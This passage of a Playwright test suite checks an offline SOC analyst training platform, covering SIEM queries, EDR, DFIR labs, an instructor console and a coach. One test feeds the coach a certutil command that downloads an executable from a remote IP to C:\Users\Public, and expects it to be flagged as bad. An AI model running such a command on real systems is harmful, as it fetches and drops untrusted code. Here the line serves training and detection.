  await page.goto(FILE + "practice.html#logs/" + encodeURIComponent("index=casedesk case=E06"));
  await expect(page.locator(".spl-status")).toContainText("events");
  await page.goto(FILE + "practice.html#endpoint/WS-LOG-05");
  await expect(page.locator(".edr-t")).toContainText("mshta.exe");
  await page.goto(FILE + "investigations.html#home");
  await expect(page).toHaveURL(/practice\.html#start/);
  expect(errors).toEqual([]);
});

test("one platform: CaseDesk SOC routes open SentinelDesk; SOAR and Firewall work; question bank loads (Phase 10c/11)", async ({ page }) => {
  const errors = trackErrors(page);
  await page.goto(FILE + "investigations.html#siem");
  await expect(page).toHaveURL(/practice\.html#logs/);
  await page.goto(FILE + "practice.html#soar/" + encodeURIComponent("S54#105401"));
  await page.getByRole("button", { name: "Approve and run" }).click();
  await page.goto(FILE + "practice.html#firewall");
  await expect(page.locator(".px-t")).toContainText("hash");
  await page.goto(FILE + "qbank.html#practice");
  await page.getByLabel("Format", { exact: true }).selectOption("mc");
  await page.locator(".qb-opt").first().click();
  await page.getByRole("button", { name: "Check" }).click();
  await expect(page.locator(".qb-fb")).toBeVisible();
  expect(errors).toEqual([]);
});

test("SIEM quick filters translate to SPL and narrow events; My Progress loads (Dec 15)", async ({ page }) => {
  const errors = trackErrors(page);
  await page.goto(FILE + "practice.html#logs");
  await expect(page.locator(".spl-status")).toContainText("events", { timeout: 30000 });
  const total = Number((await page.locator(".spl-status b").textContent())!.replace(/\D/g, ""));
  await page.locator(".lf-btn").click();
  await page.getByLabel("Filter field").selectOption("Event ID");
  await page.getByLabel("Filter operator").selectOption("equals");
  await page.getByLabel("Filter value").fill("4625");
  await expect(page.locator(".lf-spl code")).toContainText('EventID="4625"');
  await expect(page.locator(".lf-chip")).toContainText("Event ID");
  const narrowed = Number((await page.locator(".spl-status b").textContent())!.replace(/\D/g, ""));
  expect(narrowed).toBeGreaterThan(0); expect(narrowed).toBeLessThan(total);
  await page.getByRole("button", { name: "Open in search bar" }).click();
  await expect(page.getByLabel("Search query (SPL)")).toHaveValue(/EventID="4625"/);
  await expect(page.locator(".spl-status b")).toHaveText(new RegExp(narrowed.toLocaleString("en-US")));
  await expect(page.locator(".spl-fields")).toContainText("SELECTED FIELDS");
  await page.goto(FILE + "practice.html#progress");
  await expect(page.locator("h1")).toContainText("My Progress");
  expect(errors).toEqual([]);
});

test("living company: a missed attack spawns a follow-on; tickets, identity, network, incident, instructor pack and injects work offline (Dec 15)", async ({ page }, info) => {
  const errors = trackErrors(page);
  await page.goto(FILE + "practice.html#monitoring");
  await expect(page.locator(".px-queue")).toBeVisible();
  await expect(page.locator(".px-risk").first()).toBeVisible();
  const k = await page.evaluate(() => "S5#" + (window as any).CDA_PRACTICE.alerts.find((a: any) => a.sc === "S5" && a.truth.v === "TP").id);
  await page.goto(FILE + "practice.html#case/" + encodeURIComponent(k));
  await page.locator("button.px-btn.pri", { hasText: "Take ownership" }).click();
  await page.locator(".iv-ask").first().click();
  await expect(page.locator(".iv-a").first()).toBeVisible();
  await page.locator(".px-steps li").last().locator("button").click();
  await page.getByText("False Positive", { exact: true }).click();
  await page.locator(".px-step .px-row button.px-btn.pri").click();
  await expect(page.locator(".rp-steps")).toBeVisible();
  await page.goto(FILE + "practice.html#monitoring");
  await expect(page.locator(".px-queue tbody tr").first().locator(".px-fo")).toBeVisible();
  await page.goto(FILE + "practice.html#tickets");
  await expect(page.locator(".px-t")).toContainText("INC-");
  await page.getByRole("button", { name: "Shift handover report" }).click();
  await expect(page.locator("pre.px-pre")).toContainText("Attacker progress");
  await page.goto(FILE + "practice.html#network");
  await page.getByLabel("Display filter").fill("dns");
  await page.locator(".ws-bar button[type=submit]").click();
  await expect(page.locator(".ws-t tbody tr").first()).toBeVisible();
  await page.goto(FILE + "practice.html#incident");
  await expect(page.locator("h1")).toContainText("Major incident");
  const pack = path.join(info.outputDir, "pack.json"); fs.mkdirSync(info.outputDir, { recursive: true });
  fs.writeFileSync(pack, JSON.stringify({ format: "sentineldesk-shift-pack", v: 1, title: "Smoke pack", mode: "S5", speed: 120, minutes: 30, injects: [{ at: 0, kind: "manager", title: "SOC manager", text: "Status?", needsReply: true }] }));
  await page.goto(FILE + "practice.html#class");
  await page.locator("input[type=file]").first().setInputFiles(pack);
  await expect(page.locator("p.px-sub", { hasText: "Loaded:" })).toContainText("Smoke pack");
  await page.getByRole("button", { name: "▶ Start shift" }).click();
  await page.goto(FILE + "practice.html#monitoring");
  await expect(page.locator(".inj")).toContainText("SOC manager", { timeout: 10000 });
  await page.getByLabel("Your reply").fill("2 open, nothing critical");
  await page.getByRole("button", { name: "Send reply" }).click();
  await page.goto(FILE + "practice.html#progress");
  await expect(page.locator(".bd-grid")).toBeVisible();
  expect(errors).toEqual([]);
});

test("workspace tabs (Asset Inventory, ADS Library, Risk Register) and My Data & Backup work offline (Dec 15)", async ({ page }) => {
  const errors = trackErrors(page);
  await page.goto(FILE + "practice.html#assets");
  await expect(page.locator(".inv-t tbody tr").first()).toBeVisible({ timeout: 30000 });
  await page.getByLabel("Search assets").fill("DC-");
  await page.locator(".inv-t tbody tr").first().click();
  await expect(page.locator(".inv-detail")).toContainText("Installed software");
  await page.locator(".inv-tabs button", { hasText: "Vulnerabilities" }).click();
  await expect(page.locator(".inv-t")).toContainText("CVE-");
  await page.goto(FILE + "practice.html#ads");
  await page.locator(".ads-ul button").first().click();
  await expect(page.locator(".ads-doc")).toContainText("False positives");
  await page.goto(FILE + "practice.html#risks");
  await expect(page.locator(".rk-t tbody tr")).toHaveCount(30);
  await page.locator(".rk-t tbody tr").first().click();
  await expect(page.locator(".rk-detail")).toContainText("Action plan");
  await page.goto(FILE + "practice.html#data");
  await expect(page.locator("h1")).toContainText("My data");
  expect(await page.evaluate(() => (window as any).CDA_STORAGE?.mode)).toBe("local");
  expect(errors).toEqual([]);
});

test("training labs (Query Lab, hunts, DFIR, flashcards, KB, study plan), case tools and the locked instructor console work offline (Dec 15)", async ({ page }) => {
  const errs: string[] = []; page.on("pageerror", e => errs.push(e.message));
  await page.goto(FILE + "practice.html");
  await expect(page.locator("h1", { hasText: "Start here" })).toBeVisible();
  await page.goto(FILE + "practice.html#lab/Q01");
  await page.locator("#lb-q").fill("index=wineventlog EventID=4625");
  await page.getByRole("button", { name: "Check" }).click();
  await expect(page.locator(".lb-check")).toContainText("Correct");
  await page.goto(FILE + "practice.html#hunt/H01");
  await page.locator("#hq-user").fill("s.fouad"); await page.getByRole("button", { name: "Submit findings" }).click();
  await expect(page.locator(".lb-ans .ok")).toHaveCount(1);
  await page.goto(FILE + "practice.html#dfir/D1");
  await page.locator("#lb-cmd").fill("vol -f mem.raw windows.netscan"); await page.locator("#lb-cmd").press("Enter");
  await expect(page.locator(".lb-term")).toContainText("5900");
  await page.goto(FILE + "practice.html#cards/events");
  await page.getByRole("button", { name: /Show answer/ }).click(); await page.getByRole("button", { name: /Good/ }).click();
  await expect(page.locator(".lb-head")).toContainText("1 reviewed");
  await page.goto(FILE + "practice.html#kb"); await expect(page.locator(".lb-kb > li")).toHaveCount(121);
  await page.goto(FILE + "practice.html#plan"); await expect(page.locator(".lb-kpis")).toContainText("Overall readiness");
  await page.goto(FILE + "practice.html#instructor");
  await expect(page.locator(".px-side nav a[href='#instructor']")).toHaveCount(0);
  await page.locator("#ig-pw").fill("not-the-password"); await page.getByRole("button", { name: "Unlock" }).click();
  await expect(page.locator("#ig-err")).toContainText("Wrong password", { timeout: 15000 });
  const pw = process.env.CDA_INSTRUCTOR_PASSWORD;
  if (pw) { await page.locator("#ig-pw").fill(pw); await page.getByRole("button", { name: "Unlock" }).click(); await expect(page.getByRole("heading", { name: /Build a shift pack/ })).toBeVisible({ timeout: 15000 }); }
  await page.goto(FILE + "practice.html#monitoring");
  await page.locator("button[aria-label^='Take ownership']").first().click();
  await page.goto(FILE + "practice.html#monitoring/investigation"); await page.locator("a[aria-label^='Open case']").first().click();
  await page.getByRole("button", { name: "Escalation call drill" }).click();
  await page.getByRole("button", { name: "Check my call" }).click(); await expect(page.locator("dialog")).toContainText("Call score");
  await page.getByRole("button", { name: "Done", exact: true }).click();
  await page.locator(".px-steps li button").last().click();
  await page.getByText("False Positive", { exact: true }).click(); await page.getByText("No impact", { exact: true }).click();
  await page.locator(".px-step button.pri").click();
  await page.getByRole("button", { name: "Incident report" }).click(); await expect(page.locator(".lb-rub li")).toHaveCount(7);
  await page.getByRole("button", { name: "Done", exact: true }).click();
  await page.keyboard.press("Control+k"); await expect(page.locator("dialog.px-godlg input")).toBeFocused();
  await page.keyboard.type("threat hunts"); await expect(page.locator("#go-list li")).toHaveCount(1); await page.keyboard.press("Enter");
  await expect(page).toHaveURL(/#hunt$/);
  expect(errs).toEqual([]);
});

test("offline coach: staged case hints, Ask, Explain, Arabic; and 'delete all my data' wipes this browser (Dec 15)", async ({ page }) => {
  const errs: string[] = []; page.on("pageerror", e => errs.push(e.message));
  await page.goto(FILE + "practice.html#monitoring");
  await page.locator("button[aria-label^='Take ownership']").first().click();
  await page.goto(FILE + "practice.html#monitoring/investigation"); await page.locator("a[aria-label^='Open case']").first().click();
  await page.locator(".coach-toggle").click();
  await page.locator("[data-next]").click(); await page.locator("[data-next]").click();
  await expect(page.locator(".coach-body a.lk", { hasText: "Log Search for this alert" })).toBeVisible();
  await page.locator("[data-tab=ask]").click(); await page.locator("#coach-q").fill("what is event 4625?"); await page.locator("#coach-q").press("Enter");
  await expect(page.locator(".coach-body .coach-card b").first()).toContainText("4625");
  await page.locator("[data-tab=explain]").click(); await page.locator("#coach-x").fill("certutil -urlcache -split -f http://198.51.100.9/a.exe C:\\Users\\Public\\a.exe");
  await page.locator("[data-explain]").click(); await expect(page.locator(".coach-body .coach-card.bad").first()).toContainText("certutil");
  await page.locator("[data-lang]").click(); await expect(page.locator(".coach-tabs")).toContainText("تلميحات");
  await page.keyboard.press("Escape"); await expect(page.locator(".coach-panel")).toBeHidden();
  await page.goto(FILE + "practice.html#data");
  const del = page.getByRole("button", { name: "Delete all my data" }); await expect(del).toBeDisabled();
  await page.getByLabel(/Type DELETE/).fill("delete"); await del.click();
  await page.waitForURL(/practice\.html$/); await expect(page.locator("h1", { hasText: "Start here" })).toBeVisible();
  expect(await page.evaluate(() => Object.keys(localStorage).filter(k => /^soc-(practice|learn|coach)$/.test(k) && localStorage.getItem(k) !== null && localStorage.getItem(k) !== "{}").length)).toBeLessThanOrEqual(1);
  expect(errs).toEqual([]);
});

test.describe("learning pages and the site bar (file://)", () => {
  test("site bar: menus open, Escape closes, Find opens a command; phones get the menu sheet", async ({ page, isMobile }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "study.html");
    if (isMobile) {
      await page.locator(".cda-tmenu").tap();
      await expect(page.locator(".cda-groups a", { hasText: "Command library" })).toBeVisible();
      await page.keyboard.press("Escape"); await expect(page.locator(".cda-groups")).toBeHidden();
      await page.locator(".cda-tfind").tap();
    } else {
      await page.locator(".cda-groups summary", { hasText: "Reference" }).click();
      await expect(page.locator(".cda-menu a", { hasText: "Glossary" })).toBeVisible();
      await page.keyboard.press("Escape"); await expect(page.locator(".cda-menu a", { hasText: "Glossary" })).toBeHidden();
      await page.locator(".cda-findbtn").click();
    }
    await page.locator(".cda-find input").fill("netstat");
    await expect(page.locator(".cda-find li").first()).toContainText("netstat"); await page.keyboard.press("Enter");
    await page.waitForURL(/commands\.html#c-/); await expect(page.locator("details:target")).toHaveAttribute("open", "");
    expect(errors).toEqual([]);
  });
  test("glossary search and flashcards; known words are kept", async ({ page }) => {
    await page.goto(FILE + "glossary.html"); await page.locator("#q").fill("proxy");
    await expect(page.locator("#n")).toHaveText(/^\d{1,2} words?$/); const n = await page.locator("#list article:visible").count(); expect(n).toBeGreaterThan(0); expect(n).toBeLessThan(60);
    await page.locator("#fc").click(); await page.locator("#cf").click(); await page.locator("#yes").click(); await page.locator("#cx").click();
    await page.reload(); await expect(page.locator("#kn")).toHaveText("1 you know");
  });
  test("challenge: answer is closed, opens, and the result shows on the list; path shows progress", async ({ page }) => {
    await page.goto(FILE + "challenges.html#w1-s09"); const a = page.locator("#w1-s09");
    await expect(a.locator(".ch-ans")).toBeHidden(); await a.locator("summary").click(); await expect(a.locator(".ch-ans")).toBeVisible();
    await a.locator('[data-r="2"]').click(); await a.locator(".ch-top a").click(); await expect(page.locator('#list a[data-id="w1-s09"]')).toHaveAttribute("data-r", "2");
    await page.goto(FILE + "path.html"); await page.locator("#s-1-1 .tick input").check(); await page.reload(); await expect(page.locator("#s-1-1 .tick input")).toBeChecked(); await expect(page.locator("#next a").first()).toContainText("Session 02");
  });
  test("full case: open the analysis, the step is marked, the answer is kept, the library counts it", async ({ page }) => {
    const errors = trackErrors(page);
    await page.goto(FILE + "casefile/paper-key.html"); const s = page.locator("#step-1");
    await expect(s.locator(".cf-v")).toBeHidden(); await s.locator("textarea").first().fill("DNS had no answer"); await s.locator(".cf-a summary").click(); await expect(s.locator(".cf-v")).toContainText("Name poisoning");
    await page.waitForTimeout(600); await page.reload(); await expect(page.locator(".cf-nav li a").first()).toHaveClass(/done/); await expect(page.locator("#step-1 textarea").first()).toHaveValue("DNS had no answer");
    await page.goto(FILE + "cases.html"); await expect(page.locator('a[data-slug="paper-key"]')).toHaveAttribute("data-x", "1 done");
    await page.locator("#q").fill("golden ticket"); await expect(page.locator("#n")).toHaveText(/^\d{1,2} cases?$/); expect(errors).toEqual([]);
  });
  test("practice: pictures of the sessions load as files", async ({ page }) => {
    await page.goto(FILE + "index.html#/m/1/9/4/1"); const i = page.locator(".brief .ev img").first(); await expect(i).toBeVisible();
    await expect.poll(() => i.evaluate((x: HTMLImageElement) => x.naturalWidth)).toBeGreaterThan(400);
    await page.goto(FILE + "index.html#/m/1/1/9/1"); const j = page.locator(".brief .ev img").first(); await expect.poll(() => j.evaluate((x: HTMLImageElement) => x.naturalWidth)).toBeGreaterThan(400);
  });
});
